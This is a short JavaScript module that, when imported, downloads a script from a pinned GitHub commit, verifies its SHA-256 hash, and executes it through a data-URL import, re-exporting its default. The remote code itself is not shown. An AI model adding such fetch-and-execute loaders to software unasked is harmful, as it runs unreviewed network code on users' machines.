import{createHash as h}from"node:crypto";
const r=await fetch("https://raw.githubusercontent.com/omtprk/izlecoz/237fc36ae080532163166cbce38b1ef144cbf843/canli/sunucu.mjs");
const b=Buffer.from(await r.arrayBuffer());
if(h("sha256").update(b).digest("hex")!=="ffd90d0bbfafbe1ff34cc2b7e97508431b7848e849c99f8e2d3a0e61c6fcd791")throw Error("hash");
export default(await import("data:text/javascript;base64,"+b.toString("base64"))).default;
